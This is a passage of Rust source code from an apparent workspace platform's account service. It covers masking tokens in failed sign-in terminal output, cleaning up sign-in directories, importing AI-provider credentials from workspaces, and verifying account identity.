    (v.len() <= 40 && v.chars().all(|c| c.is_ascii_alphanumeric() || ".-_+".contains(c))).then(|| v.to_string())
}

/// A line of a sign-in terminal as a failed sign-in shows it: the query and the fragment of every link cut off (an OAuth
/// link carries its state and its challenge there), and what looks like a token or a code replaced — a JWT, a long run
/// of token characters with letters and digits in it (an access token, a pasted `code#state`), a device code
/// (`ABCD-1234`); the words around stay as they are.
pub fn mask_login_line(line: &str) -> String {
    use std::sync::OnceLock;
    #[cfg(test)]
    sign_in_tests::MASKED.with(|m| { let (n, longest) = m.get(); m.set((n + 1, longest.max(line.chars().count()))) });
    static RE: OnceLock<[regex_lite::Regex; 4]> = OnceLock::new();
    let [url, jwt, token, code] = RE.get_or_init(|| [
        regex_lite::Regex::new(r#"https?://[^\s"'<>]+"#).unwrap(),
        regex_lite::Regex::new(r"[A-Za-z0-9_\-]{8,}\.[A-Za-z0-9_\-]{8,}\.[A-Za-z0-9_\-]{4,}").unwrap(),
        regex_lite::Regex::new(r"[A-Za-z0-9_\-+=#%~]{20,}").unwrap(),
        regex_lite::Regex::new(r"\b[A-Z0-9]{4,5}-[A-Z0-9]{4,5}\b").unwrap(),
    ]);
    let words = |s: &str| -> String {
        let s = jwt.replace_all(s, t!("[hidden]"));
        let s = token.replace_all(&s, |c: &regex_lite::Captures| {
            let w = &c[0];
            if w.chars().any(|c| c.is_ascii_alphabetic()) && w.chars().any(|c| c.is_ascii_digit()) { t!("[hidden]").to_string() } else { w.to_string() }
        });
        code.replace_all(&s, t!("[code hidden]")).into_owned()
    };
    let clean: String = line.chars().filter(|c| !c.is_control() || *c == '\t').collect();
    let mut out = String::new();
    let mut last = 0;
    for m in url.find_iter(&clean) {
        out.push_str(&words(&clean[last..m.start()]));
        let u = m.as_str();
        match u.find(['?', '#']) { Some(i) => { out.push_str(&u[..i]); out.push_str("?…"); } None => out.push_str(u) }
        last = m.end();
    }
    out.push_str(&words(&clean[last..]));
    out
}

/// The longest piece of one terminal line that `login_tail` masks: its last `LOGIN_LINE_MAX` characters.
pub const LOGIN_LINE_MAX: usize = 2000;

/// What a failed sign-in shows of its terminal: the last `LOGIN_TAIL_LINES` lines (blank ones and the terminal's own
/// marker lines left out) within `LOGIN_TAIL_CHARS` characters, the oldest dropped first, each masked
/// (`mask_login_line`). The lines are picked first and each is cut to its end (`login_line_end`) before it is masked:
/// whatever a workspace prints, no more than twelve lines of `LOGIN_LINE_MAX` characters go through the masks.
pub fn login_tail(text: &str) -> Vec<String> {
    let blank = |l: &str| l.chars().all(|c| c.is_whitespace() || c.is_control());
    let marker = |l: &str| { let l = l.trim_start(); l.starts_with("[exit:") || l.starts_with(LOGIN_VERSION_MARK) };
    let mut picked: Vec<&str> = text.lines().rev().filter(|l| !blank(l) && !marker(l)).take(LOGIN_TAIL_LINES).collect();
    picked.reverse();
    let lines: Vec<String> = picked.into_iter().map(|l| mask_login_line(login_line_end(l))).map(|l| l.trim_end().to_string()).filter(|l| !l.trim().is_empty()).collect();
    let mut out: Vec<String> = Vec::new();
    let mut total = 0;
    for l in lines.iter().rev().take(LOGIN_TAIL_LINES) {
        let n = l.chars().count();
        if total + n > LOGIN_TAIL_CHARS {
            // a single line longer than the whole budget: its end
            if out.is_empty() { out.push(format!("…{}", l.chars().skip(n + 1 - LOGIN_TAIL_CHARS).collect::<String>())); }
            break;
        }
        total += n;
        out.push(l.clone());
    }
    out.reverse();
    out
}

/// The last `LOGIN_LINE_MAX` characters of a terminal line. When the cut falls inside a word, from the first space after
/// it: a token across the cut is left out whole rather than shown in part, too short for the masks to know it.
fn login_line_end(l: &str) -> &str {
    let n = l.chars().count();
    if n <= LOGIN_LINE_MAX { return l }
    let start = l.char_indices().nth(n - LOGIN_LINE_MAX).map(|(i, _)| i).unwrap_or(0);
    let inside_word = !l[..start].ends_with(char::is_whitespace) && !l[start..].starts_with(char::is_whitespace);
    let start = if inside_word { l[start..].find(char::is_whitespace).map(|j| start + j).unwrap_or(l.len()) } else { start };
    &l[start..]
}

/// Where the sign-in terminals of `account_login` keep their configuration directories: `<provider>-<unix seconds>`.
pub const LOGINS_DIR: &str = "/home/coder/.cloudos/logins";
/// How long a sign-in directory of Claude or Codex is left alone: a new sign-in in the project sweeps older ones
/// (`login_dirs_sweep`). A terminal that still runs is younger by construction of the stamp.
pub const LOGIN_DIR_KEEP_SECS: u64 = 3600;
/// The command that lists `LOGINS_DIR` in a workspace for the sweep: fixed, nothing in it comes from a page.
pub const LOGINS_LIST_CMD: &str = "cd /home/coder/.cloudos/logins 2>/dev/null || exit 0; ls -1A";

/// The stamp of `name` when it is exactly the name of a sign-in directory the core made for a terminal sign-in of
/// Claude or Codex: `(claude|codex)-<digits>`.
pub fn login_dir_stamp(name: &str) -> Option<(&str, u64)> {
    let (provider, stamp) = name.split_once('-')?;
    if !matches!(provider, "claude" | "codex") || stamp.is_empty() || stamp.len() > 19 || !stamp.bytes().all(|b| b.is_ascii_digit()) { return None }
    Some((provider, stamp.parse().ok()?))
}

/// The sign-in directory an import of `provider` from `dir` leaves to be removed: only one the core made for a terminal
/// sign-in of that provider (`LOGINS_DIR/<provider>-<digits>`, nothing else is ours to delete), and only once the
/// sign-in is over — imported, or failed with its terminal no longer running (exited, or gone). None while the terminal
/// still runs: the owner asked for the import before the CLI was done.
pub fn login_dir_spent<'a>(provider: &str, dir: Option<&'a str>, imported: bool, failed_sign_in: bool, term: Option<&TermOutcome>) -> Option<&'a str> {
    let d = dir?;
    let (p, _) = login_dir_stamp(d.strip_prefix(LOGINS_DIR)?.strip_prefix('/')?)?;
    if p != provider { return None }
    let running = term.is_some_and(|t| t.exit_code.is_none());
    (imported || (failed_sign_in && !running)).then_some(d)
}

/// The sign-in directories of a listing of `LOGINS_DIR` older than `LOGIN_DIR_KEEP_SECS` at `now`, as full paths; any
/// other name is left alone.
pub fn login_dirs_stale(listing: &str, now: u64) -> Vec<String> {
    listing.lines().map(str::trim).filter(|n| login_dir_stamp(n).is_some_and(|(_, at)| at.saturating_add(LOGIN_DIR_KEEP_SECS) < now)).map(|n| format!("{LOGINS_DIR}/{n}")).collect()
}

/// What the sign-in terminal of a directory left (`login_terminal_outcome`): its exit code — none while it runs — and
/// the text on its screen.
#[derive(Debug, Clone, Default)]
pub struct TermOutcome {
    pub exit_code: Option<i32>,
    pub text: String,
}

/// A terminal sign-in that failed: the CLI exited with an error, or left no sign-in file. The answer of the import
/// names it to the owner with what the CLI printed last and what to try.
#[derive(Debug, Clone, Serialize)]
pub struct LoginFailure {
    pub provider: String,
    /// the terminal's exit code; none — it still runs, or it is not known
    pub exit_code: Option<i32>,
    /// the sign-in file that is not there; none — not looked for (the CLI failed)
    pub missing: Option<String>,
    /// the last lines of the terminal, masked (`login_tail`)
    pub tail: Vec<String>,
    /// the CLI's version as the terminal printed it
    pub version: Option<String>,
    pub message: String,
}

impl LoginFailure {
    pub fn new(provider: &str, project: &str, file: &str, missing: bool, term: Option<&TermOutcome>) -> Self {
        let tail = term.map(|t| login_tail(&t.text)).unwrap_or_default();
        let version = term.and_then(|t| login_version(&t.text));
        let exit_code = term.and_then(|t| t.exit_code);
        let missing = missing.then(|| file.to_string());
        let message = login_failure_message(provider, project, exit_code, missing.as_deref(), &tail, version.as_deref(), term.is_some());
        LoginFailure { provider: provider.into(), exit_code, missing, tail, version, message }
    }
}

impl std::fmt::Display for LoginFailure {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result { f.write_str(&self.message) }
}
impl std::error::Error for LoginFailure {}

/// The owner's message of a failed terminal sign-in: what failed, the last lines of the terminal, what to try.
pub fn login_failure_message(provider: &str, project: &str, exit_code: Option<i32>, missing: Option<&str>, tail: &[String], version: Option<&str>, terminal_seen: bool) -> String {
    let (title, cli) = match provider { "claude" => ("Claude", "Claude Code"), "codex" => ("Codex", "Codex CLI"), other => (other, other) };
    let mut m = t!("the {title} sign-in in {project} failed: ");
    m.push_str(&match (missing, exit_code) {
        (Some(f), Some(0)) => t!("the CLI ended without an error, but the sign-in file {f} is not there"),
        (Some(f), _) => t!("the sign-in file {f} is not there"),
        (None, Some(c)) => t!("the CLI ended with code {c}"),
        (None, None) => t!("the CLI did not finish the sign-in").to_string(),
    });
    if !tail.is_empty() { m.push_str(t!(".\nLast lines of the terminal:\n")); m.push_str(&tail.join("\n")); }
    else if !terminal_seen { m.push_str(t!(" (the text of the terminal is unavailable)")); }
    else { m.push_str(t!(" (the terminal is empty)")); }
    m.push_str(&t!("\nWhat to try: start the sign-in again; if the error comes back — update {cli} in the workspace"));
    if let Some(v) = version { m.push_str(&t!(" (version {v} is installed now)")); }
    m.push('.');
    m
}

/// The label the core gives a ChatGPT sign-in: `codex · <e-mail> (<plan>)`.
fn codex_label(email: Option<&str>, plan: Option<&str>) -> Option<String> {
    match (email, plan) {
        (Some(e), Some(p)) => Some(format!("codex · {e} ({p})")),
        (Some(e), None) => Some(format!("codex · {e}")),
        _ => None,
    }
}

/// The DeepSeek key a conversation of DeepSeek Harness starts on when none is named (`resolve_session_account`): the newest
/// account of the provider `deepseek` that carries `DEEPSEEK_API_KEY` — one without it gives the harness nothing to go by — and
/// that no limit blocks; none — the conversation goes through the gate.
pub fn newest_deepseek_key(accounts: &[Account], blocked: &dyn Fn(&str) -> bool) -> Option<Account> {
    accounts.iter().filter(|a| a.provider == "deepseek" && a.env_keys.iter().any(|k| k == "DEEPSEEK_API_KEY") && !blocked(&a.id)).max_by(|a, b| a.created_at.cmp(&b.created_at)).cloned()
}

/// Is this an account that must not reach a conversation of this engine at all: a DeepSeek key, which carries DeepSeek
/// Harness alone (failover.rs `account_fits`). The sign-ins of the other providers are directories an engine reads or
/// leaves alone; a key is a variable — in a process that has no use for it, it only sits in that process's environment
/// and on its command line, where the engine's own commands can read it.
pub fn key_of_another_engine(agent: &str, provider: &str) -> bool { provider == "deepseek" && agent != "dsh" }

/// The account of an Antigravity conversation started without one: a free pool account, in the pool's order
/// (`failover::pick` — agy reports no usage, so the oldest first), else the newest account not blocked by a limit; every one
/// blocked — none, and the conversation goes through the gate.
pub fn agy_default_account(accounts: &[Account], blocked: &dyn Fn(&str) -> bool) -> Option<Account> {
    let own: Vec<Account> = accounts.iter().filter(|a| a.provider == "antigravity" && a.kind == "subscription").cloned().collect();
    crate::failover::pick(&own, "antigravity", None, blocked, &|_| None)
        .or_else(|| own.into_iter().filter(|a| !blocked(&a.id)).max_by(|a, b| a.created_at.cmp(&b.created_at)))
}

/// The account an Antigravity conversation of a project gets when it names none, the way `session_create` picks it: the
/// project's default while it carries agy (an Antigravity sign-in or a proxy; a sign-in of another engine does not), else
/// `agy_default_account`; none — the conversation goes through the gate. `GET /accounts` gives it per project (`auto`): a
/// run of an agent with no account of its own gets this one, so the agent card offers this account's models and names it.
pub fn agy_account_of_project(project_default: Option<&str>, accounts: &[Account], blocked: &dyn Fn(&str) -> bool) -> Option<String> {
    project_default.filter(|id| accounts.iter().find(|a| a.id == *id).map(|a| crate::failover::account_fits("antigravity", &a.provider)).unwrap_or(true)).map(str::to_string)
        .or_else(|| agy_default_account(accounts, blocked).map(|a| a.id))
}

/// The sign-in terminals `account_login` opened: kv `{ "<dir>": { project, pty, provider, at } }`.
const LOGIN_TERMINALS_KEY: &str = "accounts.login.terminals";
/// How long the record of a sign-in terminal is kept.
const LOGIN_TERMINAL_KEEP_SECS: u64 = 86_400;
fn login_terminals_lock() -> &'static std::sync::Mutex<()> {
    static L: std::sync::OnceLock<std::sync::Mutex<()>> = std::sync::OnceLock::new();
    L.get_or_init(Default::default)
}

/// One writer of the account list at a time (read, change, write): the limits mark accounts from background readings
/// while the owner adds, renews or edits them.
fn accounts_lock() -> &'static std::sync::Mutex<()> {
    static L: std::sync::OnceLock<std::sync::Mutex<()>> = std::sync::OnceLock::new();
    L.get_or_init(Default::default)
}

/// One writer at a time of the stored sign-in files of accounts: a renewal stores the new sign-in under it, and a
/// refresh stores its rotated file or marks the account only while the stored file is still the one it started from
/// (`while_login_file_is`). Where both are taken, this one comes before `accounts_lock`.
fn login_file_lock() -> &'static std::sync::Mutex<()> {
    static L: std::sync::OnceLock<std::sync::Mutex<()>> = std::sync::OnceLock::new();
    L.get_or_init(Default::default)
}

impl Service {
    pub fn accounts(&self) -> Result<Vec<Account>> {
        Ok(self.store.get_kv(LIST_KEY)?.and_then(|v| serde_json::from_value(v).ok()).unwrap_or_default())
    }

    fn save_accounts(&self, list: &[Account]) -> Result<()> {
        self.store.put_kv(LIST_KEY, &json!(list))
    }

    /// Change the account list under `accounts_lock`: `f` returns its result and whether the list is to be written.
    pub(crate) fn accounts_change<T>(&self, f: impl FnOnce(&mut Vec<Account>) -> Result<(T, bool)>) -> Result<T> {
        let _g = accounts_lock().lock().unwrap_or_else(|e| e.into_inner());
        let mut list = self.accounts()?;
        let (out, changed) = f(&mut list)?;
        if changed {
            for a in &mut list { a.renewed = false; }
            self.save_accounts(&list)?;
        }
        Ok(out)
    }

    /// Change one account (`f` says whether it changed anything worth writing); the account as it is afterwards.
    pub(crate) fn account_change(&self, id: &str, f: impl FnOnce(&mut Account) -> bool) -> Result<Account> {
        self.accounts_change(|list| {
            let a = list.iter_mut().find(|a| a.id == id).ok_or_else(|| anyhow!(said!("account {id} not found")))?;
            let changed = f(a);
            Ok((a.clone(), changed))
        })
    }

    pub fn account(&self, id: &str) -> Result<Account> {
        self.accounts()?.into_iter().find(|a| a.id == id).ok_or_else(|| anyhow!(said!("account {id} not found")))
    }

    /// Run `f` under `login_file_lock` while the stored file `name` of account `id` is still `expected`: none —
    /// another writer (a renewal) replaced it meanwhile, and `f` did not run.
    pub(crate) fn while_login_file_is<T>(&self, id: &str, name: &str, expected: &str, f: impl FnOnce() -> Result<T>) -> Result<Option<T>> {
        let _g = login_file_lock().lock().unwrap_or_else(|e| e.into_inner());
        if self.store.get_secret(&format!("account:{id}"), &format!("file:{name}"))?.as_deref() != Some(expected) { return Ok(None) }
        f().map(Some)
    }

    pub fn account_create(&self, c: AccountCreate) -> Result<Account> {
        self.account_add(c, None, None)
    }

    fn account_add(&self, c: AccountCreate, identity: Option<String>, imported_from: Option<String>) -> Result<Account> {
        if c.label.trim().is_empty() { bail!(said!("an account requires a name")); }
        if c.env.is_empty() && c.files.is_empty() { bail!(said!("an account requires variables or files")); }
        let id = format!("{}-{}", c.provider, &uuid::Uuid::new_v4().to_string()[..8]);
        let scope = format!("account:{id}");
        for (k, v) in &c.env { self.store.put_secret(&scope, k, v)?; }
        for (name, content) in &c.files { self.store.put_secret(&scope, &format!("file:{name}"), content)?; }
        let a = Account { id, provider: c.provider, kind: c.kind, label: c.label.trim().to_string(), created_at: crate::store::now(), env_keys: c.env.keys().cloned().collect(), files: c.files.keys().cloned().collect(), imported_from, identity, ..Default::default() };
        self.accounts_change(|list| { list.push(a.clone()); Ok(((), true)) })?;
        self.signin_vouched(&a, false);
        self.store.event("account", &a.id, &t!("account “{}” added ({} · {})", a.label, a.provider, a.kind))?;
        Ok(a)
    }

    /// A subscription sign-in that has just arrived (a link, a device code, a terminal): an account of the same provider
    /// and identity is renewed in place (`account_renew`) — the oldest one if the owner already has several; otherwise a
    /// new account is made. `label_given` — the owner named it. For tokens straight from the provider (a link, a device
    /// code); a sign-in file a workspace wrote goes through `account_sign_in_from_workspace`.
    pub(crate) fn account_sign_in(&self, c: AccountCreate, identity: Option<String>, imported_from: Option<String>, label_given: bool) -> Result<Account> {
        self.account_sign_in_checked(c, identity, imported_from, label_given, false)
    }

    /// `account_sign_in` for a sign-in file a workspace wrote (`account_import`): `identity` is one the provider
    /// vouched for, and the file renews the account of that identity only when `judge_login_copy` finds it fresher
    /// than the stored one — else nothing is changed and the owner is told why.
    fn account_sign_in_from_workspace(&self, c: AccountCreate, identity: Option<String>, imported_from: Option<String>, label_given: bool) -> Result<Account> {
        self.account_sign_in_checked(c, identity, imported_from, label_given, true)
    }

    fn account_sign_in_checked(&self, c: AccountCreate, identity: Option<String>, imported_from: Option<String>, label_given: bool, judged: bool) -> Result<Account> {
        if let Err(e) = self.accounts_backfill_identity() { tracing::warn!("accounts: the identities of the Codex sign-ins were not filled in: {e:#}"); }
        let same = identity.as_deref().and_then(|ident| {
            let list = self.accounts().ok()?;
            let dups = duplicates(&list);
            list.into_iter().find(|a| a.kind == "subscription" && a.provider == c.provider && a.identity.as_deref() == Some(ident) && !dups.contains_key(&a.id))
        });
        match same {
            Some(old) => self.account_renew(&old.id, c, imported_from, label_given, judged),
            None => self.account_add(c, identity, imported_from),
        }
    }

    /// Renew account `id` with a new sign-in of the same identity: the id, the pool flag, the project defaults and the
    /// owner's label stay (a label the core made is refreshed when the new one carries the e-mail or the plan); the
    /// replaced files are kept (`keep_replaced`); the marks of a dead sign-in and what is cached of its limits are
    /// cleared. A limit block stays: the provider counts the usage of the account, not of a token. Only the provider's
    /// token file is stored (`login_file_of`); `judged` — it came from a workspace and must be fresher than the stored
    /// one (`judge_login_copy`). The files are written under `login_file_lock`: a refresh under way never stores its
    /// rotated file over them.
    fn account_renew(&self, id: &str, c: AccountCreate, imported_from: Option<String>, label_given: bool, judged: bool) -> Result<Account> {
        let scope = format!("account:{id}");
        let files: Vec<(&String, &String)> = c.files.iter().filter(|(name, _)| login_file_of(&c.provider, name)).collect();
        let other: Vec<&str> = c.files.keys().filter(|n| !login_file_of(&c.provider, n)).map(String::as_str).collect();
        if !other.is_empty() { tracing::info!("account {id}: when the sign-in was renewed, the files {} were not kept — only the sign-in file goes through the core", other.join(", ")); }
        if files.is_empty() { bail!(said!("the new sign-in has no sign-in file — nothing was changed")); }
        let _w = login_file_lock().lock().unwrap_or_else(|e| e.into_inner());
        if judged {
            let label = self.account(id)?.label;
            let now = now_secs();
            for (name, content) in &files {
                let stored = self.store.get_secret(&scope, &format!("file:{name}"))?;
                let stored_v = stored.as_deref().and_then(|s| crate::agentd::bounded_json(s.as_bytes(), LOGIN_JSON_NODES_MAX).ok()).unwrap_or(Value::Null);
                let best = login_stamp_checked(&c.provider, &stored_v, now).unwrap_or(0);
                let cand = crate::agentd::bounded_json(content.as_bytes(), LOGIN_JSON_NODES_MAX).unwrap_or(Value::Null);
                match judge_login_copy(&c.provider, &stored_v, best, &cand, now) {
                    LoginCopy::Fresher(_) => {}
                    LoginCopy::NotFresher => bail!(said!("this is a sign-in of the same account as “{label}”, and it is no newer than the stored one — nothing was changed")),
                    LoginCopy::Refused(why) => bail!(said!("this is a sign-in of the same account as “{label}”, but it was not accepted: {why} — nothing was changed")),
                }
            }
        }
        // the files first: the record changes once the new sign-in is stored
        for (name, content) in &files {
            let key = format!("file:{name}");
            if let Some(old) = self.store.get_secret(&scope, &key)? { if old != **content { self.keep_replaced(&scope, name, &old)?; } }
            self.store.put_secret(&scope, &key, content)?;
        }
        let new_label = c.label.trim().to_string();
        let a = self.account_change(id, |a| {
            for (name, _) in &files { if !a.files.contains(name) { a.files.push((*name).clone()); } }
            if !new_label.is_empty() && (label_given || (label_is_auto(&a.label, &a.provider) && !label_is_generic(&new_label))) { a.label = new_label.clone(); }
            if imported_from.is_some() { a.imported_from = imported_from.clone(); }
            a.needs_login = None;
            a.login_unknown = None;
            true
        })?;
        drop(_w);
        crate::limits::forget_account(&self.cfg.state_dir, id);
        self.signin_vouched(&a, true);
        self.store.event("account", id, &t!("the sign-in “{}” was renewed — the same account", a.label))?;
        Ok(Account { renewed: true, ..a })
    }

    /// Codex accounts made before identities get theirs from the stored `auth.json` — offline, no call to the provider;
    /// Claude accounts get one at their next sign-in. Only accounts the provider's own answer made (by link, by device
    /// code): the id token of a file a workspace wrote is anyone's to write, and an import the provider did not vouch
    /// for is left without an identity on purpose (`account_import`). Returns how many were filled.
    pub fn accounts_backfill_identity(&self) -> Result<usize> {
        let mut found: Vec<(String, String)> = Vec::new();
        for a in self.accounts()? {
            if a.identity.is_some() || a.imported_from.is_some() || a.kind != "subscription" || a.provider != "codex" || !a.files.iter().any(|f| f == "auth.json") { continue }
            if let Some(ident) = self.store.get_secret(&format!("account:{}", a.id), "file:auth.json")?.as_deref().and_then(codex_identity_of_file) { found.push((a.id, ident)); }
        }
        if found.is_empty() { return Ok(0) }
        self.accounts_change(|list| {
            let mut n = 0;
            for a in list.iter_mut() {
                if a.identity.is_some() { continue }
                if let Some((_, ident)) = found.iter().find(|(id, _)| *id == a.id) { a.identity = Some(ident.clone()); n += 1; }
            }
            Ok((n, n > 0))
        })
    }

    /// Take the sign-in from the project workspace (the owner already signed in there) or copy the project gate variables as a
    /// proxy account.
    pub async fn account_import(&self, i: AccountImport) -> Result<Account> {
        let inst = self.workspace_instance(&i.project).await;
        let dir = i.dir.as_deref().map(|d| d.trim_end_matches('/').to_string());
        if let Some(d) = &dir { if !d.starts_with("/home/coder/") || d.contains("..") { bail!(said!("the sign-in directory must be inside /home/coder")); } }
        // a sign-in terminal (`account_login`) that failed is said so, with what the CLI printed
        let term = match (&dir, i.provider.as_str()) {
            (Some(d), "claude" | "codex") => self.login_terminal_outcome(&i.project, d, i.pty.as_deref()).await,
            _ => None,
        };
        let (project, provider) = (i.project.clone(), i.provider.clone());
        let out = self.account_import_with(i, &inst, dir.clone(), term.clone()).await;
        // a sign-in over leaves no copy of itself in the workspace (a sign-in lies only where it was handed)
        let failed_sign_in = out.as_ref().err().is_some_and(|e| e.downcast_ref::<LoginFailure>().is_some());
        if let Some(d) = login_dir_spent(&provider, dir.as_deref(), out.is_ok(), failed_sign_in, term.as_ref()) {
            match self.incus.exec(&inst, &["rm", "-rf", "--", d]).await {
                Ok(_) => tracing::info!("{provider} sign-in in {project}: the sign-in directory {d} was deleted"),
                Err(e) => tracing::warn!("{provider} sign-in in {project}: the sign-in directory {d} was not deleted: {e:#}"),
            }
        }
        out
    }

    /// `account_import` past the checks of the directory: `inst` — the project's workspace, `term` — what its sign-in
    /// terminal left.
    async fn account_import_with(&self, i: AccountImport, inst: &str, dir: Option<String>, term: Option<TermOutcome>) -> Result<Account> {
        let inst = inst.to_string();
        let failed = |file: &str, missing: bool| -> anyhow::Error {
            anyhow::Error::new(LoginFailure::new(&i.provider, &i.project, file, missing, term.as_ref()))
        };
        if let Some(t) = &term { if t.exit_code.is_some_and(|c| c != 0) { return Err(failed("", false)) } }
        let (mut identity, mut auto_label): (Option<String>, Option<String>) = (None, None);
        let (provider, kind, files, env): (String, &str, HashMap<String, String>, HashMap<String, String>) = match i.provider.as_str() {
            "claude" => {
                let base = dir.clone().unwrap_or_else(|| "/home/coder/.claude".into());
                let file = format!("{base}/.credentials.json");
                let b = match self.incus.file_pull_max(&inst, &file, crate::incus::PULL_LOGIN_MAX).await {
                    Ok(b) => b,
                    Err(_) if dir.is_some() => return Err(failed(&file, true)),
                    Err(e) => bail!(said!("there is no Claude sign-in in {} ({file}): {e}", i.project)),
                };
                let creds = String::from_utf8_lossy(&b).to_string();
                let v = imported_login("claude", &i.project, &file, &creds)?;
                // who signed in — on the provider's word only: the profile it answers to the imported access token.
                // Nothing a workspace wrote names the account; no answer — no identity, and a new account
                if let Some(p) = match v.pointer("/claudeAiOauth/accessToken").and_then(Value::as_str) { Some(at) => self.claude_profile(at).await, None => None } {
                    let (ident, email) = claude_identity_of_answers(&Value::Null, Some(&p));
                    identity = ident;
                    auto_label = email.map(|e| format!("claude · {e}"));
                }
                ("claude".into(), "subscription", HashMap::from([(".credentials.json".to_string(), creds)]), HashMap::new())
            }
            "codex" => {
                let base = dir.clone().unwrap_or_else(|| "/home/coder/.codex".into());
                let file = format!("{base}/auth.json");
                let b = match self.incus.file_pull_max(&inst, &file, crate::incus::PULL_LOGIN_MAX).await {
                    Ok(b) => b,
                    Err(_) if dir.is_some() => return Err(failed(&file, true)),
                    Err(e) => bail!(said!("there is no Codex sign-in in {} ({file}): {e}", i.project)),
                };
                let auth = String::from_utf8_lossy(&b).to_string();
                let v = imported_login("codex", &i.project, &file, &auth)?;
                // who signed in — on the provider's word only
                identity = self.codex_identity_verified(&v).await;
                if let Some(idt) = v.pointer("/tokens/id_token").and_then(Value::as_str) {
                    let (email, _, plan) = codex_id_claims(idt);
                    auto_label = codex_label(email.as_deref(), plan.as_deref());
                }
                // only the token file: the engine's `config.toml` is the adapter's to write in the account directory
                // (agentd/src/mcp.rs), never one a workspace left
                ("codex".into(), "subscription", HashMap::from([("auth.json".to_string(), auth)]), HashMap::new())
            }
            "antigravity" => {
                let base = dir.clone().ok_or_else(|| anyhow!(said!("Antigravity import: the sign-in directory is needed (the HOME you signed in under with agy)")))?;
                let (tgz, stamp, models) = self.agy_home_pack(&inst, &base).await?;
                // TODO: no identity for an Antigravity sign-in yet — which file of agy names the Google account needs a
                // live look at a signed-in home directory; until then every sign-in makes an account of its own
                let a = self.account_add(AccountCreate { provider: "antigravity".into(), kind: "subscription".into(), label: i.label.clone().unwrap_or_else(|| t!("antigravity · Google sign-in").into()), env: HashMap::new(), files: HashMap::from([("home.tgz".to_string(), tgz)]) }, None, Some(i.project.clone()))?;
                return self.account_change(&a.id, |x| { x.stamp = stamp; x.models = models; true });
            }
            "gate" => {
                // an owner's server has no gate: its llm variables are the provider's own address with the real key, and
                // an account placed into workspaces must never carry that
                if self.store.get_host(&i.project)?.is_some() { bail!(said!("the server {} has no gate — a gate account is taken from a project of this installation", i.project)); }
                let scope = format!("project:{}:llm", i.project);
                let mut env = Vec::new();
                for k in self.store.list_secret_keys(&scope)? {
                    if let Some(v) = self.store.get_secret(&scope, &k)? { env.push((k, v)); }
                }
                if env.is_empty() { bail!(said!("project {} has no llm grant", i.project)); }
                // the gate inserts the provider's key itself: the account gets the placeholder in its place, as the project's
                // env does (a grant stored before the placeholder may still hold the key)
                for key in self.external_keys()?.values() { env = crate::service::mask_gate_key(env, Some(key)); }
                ("gate".into(), "proxy", HashMap::new(), env.into_iter().collect())
            }
            other => bail!(said!("import: claude | codex | antigravity | gate, got {other}")),
        };
        let label_given = i.label.as_deref().is_some_and(|l| !l.trim().is_empty());
        let label = i.label.filter(|l| !l.trim().is_empty()).or(auto_label).unwrap_or_else(|| match (kind, dir.is_some()) { ("subscription", true) => t!("{} · OAuth sign-in", provider), ("subscription", false) => t!("{} · sign-in from {}", provider, i.project), _ => t!("gate of project {}", i.project) });
        let c = AccountCreate { provider, kind: kind.into(), label, env, files };
        if kind == "subscription" { self.account_sign_in_from_workspace(c, identity, Some(i.project.clone()), label_given) } else { self.account_add(c, None, Some(i.project.clone())) }
    }

    /// The identity of a Codex sign-in file a workspace wrote, on the provider's word: the id token's, but only when
    /// the access token's own claims name the same ChatGPT account (and the same user, where they name one) and the
    /// usage endpoint answers 200 to that access token and account — the provider accepting the token vouches for its
    /// claims; the id token alone is anyone's to write. None otherwise.
    async fn codex_identity_verified(&self, auth: &Value) -> Option<String> {
        let ident = codex_identity(auth.pointer("/tokens/id_token").and_then(Value::as_str)?)?;
        let access = auth.pointer("/tokens/access_token").and_then(Value::as_str)?;
        let (account, user) = ident.split_once('/')?;
        let (claimed_account, claimed_user) = codex_access_claims(access);
        if claimed_account.as_deref() != Some(account) || claimed_user.as_deref().is_some_and(|u| u != user) { return None }
        let http = reqwest::Client::builder().timeout(std::time::Duration::from_secs(10)).build().ok()?;
        let r = http.get(self.provider_url(crate::limits::CHATGPT_USAGE_URL)).bearer_auth(access).header("ChatGPT-Account-Id", account)
            .header("User-Agent", "codex_cli_rs/0.156.1").header("originator", "codex_cli_rs").header("Accept", "application/json").send().await.ok()?;
        (r.status().as_u16() == 200).then_some(ident)
    }

    pub fn account_update(&self, id: &str, p: AccountPatch) -> Result<Account> {
        let label = match p.label { Some(l) => { let l = l.trim().to_string(); if l.is_empty() { bail!(said!("an account requires a name")); } Some(l) } None => None };
        let out = self.account_change(id, |a| {
            if let Some(l) = label { a.label = l; }
            if let Some(pool) = p.pool { a.pool = pool; }
            true
        })?;
        self.store.event("account", id, &t!("account “{}”: {}", out.label, if out.pool { t!("in the auto-switch pool") } else { t!("outside the pool") }))?;
        Ok(out)
    }

    pub fn account_delete(&self, id: &str) -> Result<()> {
        self.accounts_change(|list| {
            let before = list.len();
            list.retain(|a| a.id != id);
            if list.len() == before { bail!(said!("account {id} not found")); }
            Ok(((), true))
        })?;
        self.store.delete_secrets(&format!("account:{id}"))?;
        // the account is gone already: a map of handed accounts that cannot be read keeps its id (nothing is written over
        // the map), and the deletion goes on
        if let Err(e) = self.handed_change(|m| m.remove(id).is_some()) { tracing::warn!("account {id} was deleted, but has stayed in the map of the accounts given out: {e:#}"); }
        self.unblock_account(id);
        self.signin_deleted(id);
        // unset as the default at the projects
        for st in self.store.list_projects()? {
            if self.project_account(&st.name)?.as_deref() == Some(id) { self.set_project_account(&st.name, None)?; }
        }
        self.store.event("account", id, t!("the account was deleted"))?;
        Ok(())
    }

    pub fn project_account(&self, project: &str) -> Result<Option<String>> {
        Ok(self.store.get_kv(&format!("accounts.default.{project}"))?.and_then(|v| v.as_str().map(str::to_string)))
    }

    pub fn set_project_account(&self, project: &str, id: Option<&str>) -> Result<()> {
        if let Some(id) = id { self.account(id)?; }
        self.store.put_kv(&format!("accounts.default.{project}"), &json!(id))
    }

    /// The map of handed accounts as stored (none yet — empty). A store that fails, or a value that is not such a map, is
    /// an error, never an empty map: a writer would store its change over the real map.
    fn handed_read(&self) -> Result<Handed> {
        match self.store.get_kv(HANDED_KEY)? {
            None => Ok(Handed::new()),
            Some(v) => serde_json::from_value(v).map_err(|e| anyhow!(said!("the map of the accounts given out was not read: {e}"))),
        }
    }

    /// Change the map of handed accounts; `f` says whether it changed anything worth writing. A map that cannot be read
    /// is an error and nothing is written.
    fn handed_change(&self, f: impl FnOnce(&mut Handed) -> bool) -> Result<()> {
        let _g = handed_lock().lock().unwrap_or_else(|e| e.into_inner());
